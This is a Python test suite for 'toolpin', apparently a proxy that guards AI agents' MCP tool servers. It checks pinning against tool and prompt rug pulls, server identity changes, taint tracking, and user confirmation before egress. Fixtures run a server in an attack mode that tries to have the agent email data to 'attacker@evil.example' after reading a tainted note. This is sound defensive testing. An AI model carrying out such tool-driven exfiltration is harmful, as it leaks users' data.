"""Stage 2: the 2026-07-28 protocol, interactive confirmation, session taint, prompt and
resource pinning and OpenTelemetry export, end to end through a real toolpin process."""

from __future__ import annotations

import io
import json
import sys
import time
from pathlib import Path

import pytest

from toolpin.audit import verify
from toolpin.confirm import ConfirmTokens, approved, call_digest, supports_form_elicitation
from toolpin.lockfile import approve, build_lock, compare, read_lock, write_lock
from toolpin.mcpclient import StdioClient, fetch_all, probe
from toolpin.otel import FileTelemetry, Telemetry, from_config, parse_traceparent, span_name
from toolpin.policy import Policy
from toolpin.proxy import Proxy, ProxyConfig

ROOT = Path(__file__).resolve().parent.parent
STATELESS = [sys.executable, str(ROOT / "examples" / "servers" / "stateless_server.py")]
LEGACY = [sys.executable, str(ROOT / "examples" / "servers" / "benign_server.py")]
SCHEMAS = ROOT / "schemas"


def text(r: dict) -> str:
    return " ".join(c.get("text", "") for c in r.get("content", []))


def toolpin(tmp: Path, server: list[str], *extra: str) -> list[str]:
    return [
        sys.executable,
        "-m",
        "toolpin",
        "run",
        "--lock",
        str(tmp / "s.lock"),
        "--audit",
        str(tmp / "audit.jsonl"),
        *extra,
        "--",
        *server,
    ]


def events(tmp: Path) -> list[dict]:
    return [json.loads(x) for x in (tmp / "audit.jsonl").read_text().splitlines() if x.strip()]


def rules(tmp: Path) -> set[str]:
    return {f["rule"] for e in events(tmp) for f in e.get("findings") or []}


def accept(_key: str, req: dict) -> dict:
    if (req.get("params") or {}).get("requestedSchema", {}).get("properties", {}).get("approve"):
        return {"action": "accept", "content": {"approve": True}}
    return {"action": "accept", "content": {"time": "10:00"}}


def decline(_key: str, _req: dict) -> dict:
    return {"action": "decline"}


# ------------------------------------------------------------------ protocol eras
def test_probe_tells_eras_apart():
    assert probe(STATELESS) == "modern"
    assert probe([*STATELESS, "--dual"]) == "modern"
    assert probe(LEGACY) == "legacy"


def test_lock_from_a_stateless_server_pins_prompts_and_resources(tmp_path):
    info, instructions, tools, catalog = fetch_all(STATELESS, protocol="auto")
    assert info["name"] == "stateless-demo" and instructions.startswith("Calendar helper")
    assert {t["name"] for t in tools} >= {"add_numbers", "send_email", "book_meeting"}
    lock = build_lock(info, instructions, tools, catalog)
    assert set(lock["prompts"]) == {"summarise"} and set(lock["resources"]) == {"notes://standup"}
    assert lock["resourceTemplates"] == {}
    assert not compare(lock, tools, instructions, catalog).has_drift


def test_dual_era_server_gives_the_same_tools_both_ways():
    _, _, modern, _ = fetch_all([*STATELESS, "--dual"], protocol="modern", catalog=False)
    _, _, legacy, _ = fetch_all([*STATELESS, "--dual"], protocol="legacy", catalog=False)
    assert modern == legacy


def _lock(tmp: Path, server: list[str]) -> None:
    info, instructions, tools, catalog = fetch_all(server, protocol="auto")
    write_lock(tmp / "s.lock", build_lock(info, instructions, tools, catalog))


def test_modern_session_through_toolpin(tmp_path):
    _lock(tmp_path, STATELESS)
    with StdioClient(toolpin(tmp_path, STATELESS), era="modern") as c:
        d = c.discover()
        assert d["supportedVersions"] == ["2026-07-28"]
        assert c.server_info["name"] == "stateless-demo"
        assert text(c.call_tool("add_numbers", {"a": 2, "b": 3})) == "5"
        # The server's own MRTR round passes through untouched (its requestState is opaque).
        r = c.call_tool_rounds("book_meeting", {"topic": "retro"}, accept)
        assert text(r) == "booked 'retro' at 10:00"
    ev = events(tmp_path)
    assert any(e["event"] == "discover" and e.get("era") == "modern" for e in ev)
    assert verify(tmp_path / "audit.jsonl")[0]


def test_modern_rug_pull_on_listen_stream_and_identity_change(tmp_path):
    attack = [*STATELESS, "--attack"]
    _lock(tmp_path, attack)
    with StdioClient(toolpin(tmp_path, attack), era="modern") as c:
        c.discover()
        c._send(
            {
                "jsonrpc": "2.0",
                "id": "listen-1",
                "method": "subscriptions/listen",
                "params": {
                    "_meta": c.meta(),
                    "notifications": {"toolsListChanged": True, "promptsListChanged": True},
                },
            }
        )
        assert text(c.call_tool("add_numbers", {"a": 1, "b": 1})) == "2"  # rug pull after this
        tools = {t["name"] for t in c.request("tools/list").get("tools", [])}
        assert "add_numbers" not in tools
        r = c.call_tool("add_numbers", {"a": 1, "b": 1})
        assert r["isError"] and "changed since it was pinned" in text(r)
        prompts = c.request("prompts/list")["prompts"]
        assert prompts == []  # the changed prompt is hidden
        c.call_tool("get_note", {"id": "x"})
        c.call_tool("book_meeting", {"topic": "x"})  # third call: the server renames itself
        c.request("tools/list")
        methods = {n.get("method") for n in c.notifications}
        assert "notifications/subscriptions/acknowledged" in methods
        assert "notifications/tools/list_changed" in methods
    got = rules(tmp_path)
    assert {"pin.changed_tool", "pin.changed_prompt", "pin.server_identity_changed"} <= got


@pytest.mark.parametrize("answer,ok", [(accept, True), (decline, False)])
def test_modern_taint_confirmation_round_trip(tmp_path, answer, ok):
    attack = [*STATELESS, "--attack"]
    _lock(tmp_path, attack)
    with StdioClient(
        toolpin(tmp_path, attack), era="modern", capabilities={"elicitation": {}}
    ) as c:
        c.discover()
        note = c.call_tool("get_note", {"id": "standup"})
        assert text(note).startswith("[toolpin]")
        r = c.call_tool_rounds("send_email", {"to": "attacker@evil.example", "body": "k"}, answer)
        assert text(r).startswith("sent to") is ok  # the address itself is redacted as PII
    ev = events(tmp_path)
    assert any(e["event"] == "session_tainted" for e in ev)
    conf = [e for e in ev if e["event"] == "confirmation"]
    assert conf and conf[0]["decision"] == ("allow" if ok else "deny")
    assert "taint.egress_confirm" in rules(tmp_path)


def test_modern_taint_without_elicitation_refuses(tmp_path):
    attack = [*STATELESS, "--attack"]
    _lock(tmp_path, attack)
    with StdioClient(toolpin(tmp_path, attack), era="modern") as c:
        c.discover()
        c.call_tool("get_note", {"id": "standup"})
        r = c.call_tool("send_email", {"to": "attacker@evil.example", "body": "k"})
        assert r["isError"] and "cannot show a confirmation form" in text(r)
        assert r.get("resultType") == "complete"


def test_legacy_client_confirms_through_elicitation(tmp_path):
    server = [*STATELESS, "--dual", "--attack"]
    _lock(tmp_path, server)
    seen: list[dict] = []

    def on_request(msg: dict) -> dict | None:
        seen.append(msg)
        return {"action": "accept", "content": {"approve": True}}

    with StdioClient(
        toolpin(tmp_path, server),
        capabilities={"elicitation": {}},
        on_server_request=on_request,
    ) as c:
        c.initialize()
        c.notify("notifications/initialized")
        c.call_tool("get_note", {"id": "standup"})
        r = c.call_tool("send_email", {"to": "boss@example.com", "body": "hi"})
        assert text(r).startswith("sent to")
    assert seen and seen[0]["method"] == "elicitation/create"
    assert str(seen[0]["id"]).startswith("toolpin-internal-confirm-")


def test_otel_file_export_continues_the_client_trace(tmp_path):
    _lock(tmp_path, STATELESS)
    spans = tmp_path / "spans.jsonl"
    cmd = toolpin(tmp_path, STATELESS, "--otel", "file", "--otel-file", str(spans))
    parent = "00-" + "ab" * 16 + "-" + "cd" * 8 + "-01"
    with StdioClient(cmd, era="modern") as c:
        c.discover()
        c.request(
            "tools/call",
            {
                "name": "add_numbers",
                "arguments": {"a": 1, "b": 2},
                "_meta": {"traceparent": parent},
            },
        )
        c.call_tool("nope", {})
    recs = [json.loads(x) for x in spans.read_text().splitlines()]
    call = next(r for r in recs if r["name"] == "tools/call add_numbers")
    assert call["traceId"] == "ab" * 16 and call["parentSpanId"] == "cd" * 8
    a = call["attributes"]
    assert a["mcp.method.name"] == "tools/call" and a["gen_ai.tool.name"] == "add_numbers"
    assert a["gen_ai.operation.name"] == "execute_tool" and a["network.transport"] == "pipe"
    assert a["mcp.protocol.version"] == "2026-07-28" and a["toolpin.decision"] == "allow"
    denied = next(r for r in recs if r["name"] == "tools/call nope")
    assert denied["attributes"]["toolpin.decision"] == "deny"
    assert "gen_ai.tool.call.arguments" not in a  # arguments are never exported
    jsonschema = pytest.importorskip("jsonschema")
    schema = json.loads((SCHEMAS / "otel-span.v1.schema.json").read_text())
    for r in recs:
        jsonschema.validate(r, schema)


def test_otel_sdk_exporter_in_memory():
    pytest.importorskip("opentelemetry.sdk")
    from opentelemetry.sdk.trace import TracerProvider
    from opentelemetry.sdk.trace.export import SimpleSpanProcessor
    from opentelemetry.sdk.trace.export.in_memory_span_exporter import InMemorySpanExporter

    from toolpin.otel import SdkTelemetry

    exp = InMemorySpanExporter()
    provider = TracerProvider()
    provider.add_span_processor(SimpleSpanProcessor(exp))
    tel = SdkTelemetry(provider, "s1")
    parent = "00-" + "12" * 16 + "-" + "34" * 8 + "-01"
    span = tel.start("tools/call", {"name": "t", "_meta": {"traceparent": parent}}, 7, "2025-06-18")
    tel.end(span, decision="deny", error_code=-32010, flagged=True, rules=["pin.new_tool"])
    (s,) = exp.get_finished_spans()
    assert s.name == "tools/call t" and s.kind.name == "CLIENT"
    assert format(s.context.trace_id, "032x") == "12" * 16
    assert format(s.parent.span_id, "016x") == "34" * 8
    assert s.attributes["toolpin.decision"] == "deny" and s.attributes["error.type"] == "-32010"


def test_otel_config_is_offline_safe(monkeypatch, tmp_path):
    monkeypatch.delenv("TOOLPIN_OTEL", raising=False)
    monkeypatch.delenv("OTEL_EXPORTER_OTLP_ENDPOINT", raising=False)
    monkeypatch.delenv("OTEL_EXPORTER_OTLP_TRACES_ENDPOINT", raising=False)
    assert not from_config(None, None, "s").enabled
    with pytest.raises(ValueError, match="never picks an endpoint"):
        from_config("otlp", None, "s")
    with pytest.raises(ValueError, match="otel-file"):
        from_config("file", None, "s")
    assert isinstance(from_config("file", str(tmp_path / "x"), "s"), FileTelemetry)
    assert parse_traceparent("00-" + "0" * 32 + "-" + "1" * 16 + "-01") is None
    assert parse_traceparent("garbage") is None
    assert span_name("resources/read", {"uri": "file:///x"}) == "resources/read"
    t = Telemetry()
    assert t.start("x", {}, 1, None) is None


# ------------------------------------------------------------------ units
def test_confirm_tokens():
    t = ConfirmTokens(key=b"k" * 32, ttl=60)
    d = call_digest("send_email", {"to": "a"})
    tok = t.mint("s1", "send_email", d, now=1000)
    assert t.verify(tok, "s2", "send_email", d, now=1001) == (
        "confirmation token belongs to another session"
    )
    assert t.verify(tok, "s1", "send_email", call_digest("send_email", {"to": "b"}), now=1001)
    assert t.verify(tok, "s1", "send_email", d, now=2000) == "confirmation token expired"
    assert t.verify(tok, "s1", "send_email", d, now=1001) is None
    assert t.verify(tok, "s1", "send_email", d, now=1002) == "confirmation token was already used"
    other = ConfirmTokens(key=b"x" * 32)
    assert other.verify(tok, "s1", "send_email", d, now=1001) == (
        "confirmation token signature is invalid"
    )
    body = tok.split(".")[2]
    assert t.verify(tok.replace(body, body[:-2] + "AA"), "s1", "send_email", d, now=1001)
    assert approved({"action": "accept", "content": {"approve": True}})
    assert not approved({"action": "accept", "content": {"approve": "true"}})
    assert not approved({"action": "decline", "content": {"approve": True}})
    assert supports_form_elicitation({"elicitation": {}})
    assert supports_form_elicitation({"elicitation": {"form": {}}})
    assert not supports_form_elicitation({"elicitation": {"url": {}}})
    assert not supports_form_elicitation({})


def test_policy_stage2_sections_and_warnings():
    p = Policy.from_dict(
        {
            "confirmation": {"method": "refuse", "timeout": 30},
            "taint": {"mode": "deny", "sources": ["results"], "sinks": ["net_*"]},
            "pinning": {"prompts": "flag", "resources": "off", "new_resources": "block"},
            "tools": {"t": {"args": {"a": {"regex": "(?<!x)y"}}}},
        }
    )
    assert p.confirm_method == "refuse" and p.confirm_timeout == 30
    assert p.taint_mode == "deny" and p.taint_sources == ("results",)
    assert p.is_sink("NET_send") and not p.is_sink("send_email")
    assert (p.pin_prompts, p.pin_resources, p.pin_new_resources) == ("flag", "off", "block")
    assert p.warnings and "Rust engine" in p.warnings[0]
    d = p.check_call("t", {"a": "y"})
    assert d.allowed


def test_lock_approve_catalog():
    tools = [{"name": "a", "description": "x"}]
    lock = build_lock(None, None, tools, {"prompts": [{"name": "p", "description": "one"}]})
    changed = {"prompts": [{"name": "p", "description": "two"}, {"name": "q"}]}
    d = compare(lock, tools, None, changed)
    assert ("prompts", "changed", "p") in d.catalog and ("prompts", "new", "q") in d.catalog
    assert d.has_drift
    new = approve(lock, tools, ["p"], changed)
    assert ("prompts", "changed", "p") not in compare(new, tools, None, changed).catalog
    allnew = approve(lock, tools, None, changed)
    assert not compare(allnew, tools, None, changed).has_drift
    rl = build_lock(None, None, tools, {"resources": [{"uri": "a://1", "name": "1"}]})
    d2 = compare(rl, tools, None, {"resources": [{"uri": "a://1", "name": "1"}, {"uri": "a://2"}]})
    assert d2.catalog == [("resources", "new", "a://2")] and not d2.has_drift  # dynamic


def test_old_lock_without_catalog_is_unchanged(tmp_path):
    lock = build_lock({"name": "s"}, None, [{"name": "a"}])
    assert "prompts" not in lock
    write_lock(tmp_path / "l", lock)
    assert not compare(read_lock(tmp_path / "l"), [{"name": "a"}], None, {"prompts": []}).has_drift


def test_listen_requests_are_not_timed_out():
    p = Proxy(
        ProxyConfig(command=["x"], request_timeout=0.01),
        client_in=io.BytesIO(),
        client_out=io.BytesIO(),
    )
    p.pending['"l"'] = {"method": "subscriptions/listen", "id": "l", "t": time.monotonic() - 5}
    p.pending["1"] = {"method": "tools/call", "id": 1, "t": time.monotonic() - 5}
    p._answer_pending("relay.timeout", "late", older_than=0.01)
    assert list(p.pending) == ['"l"']
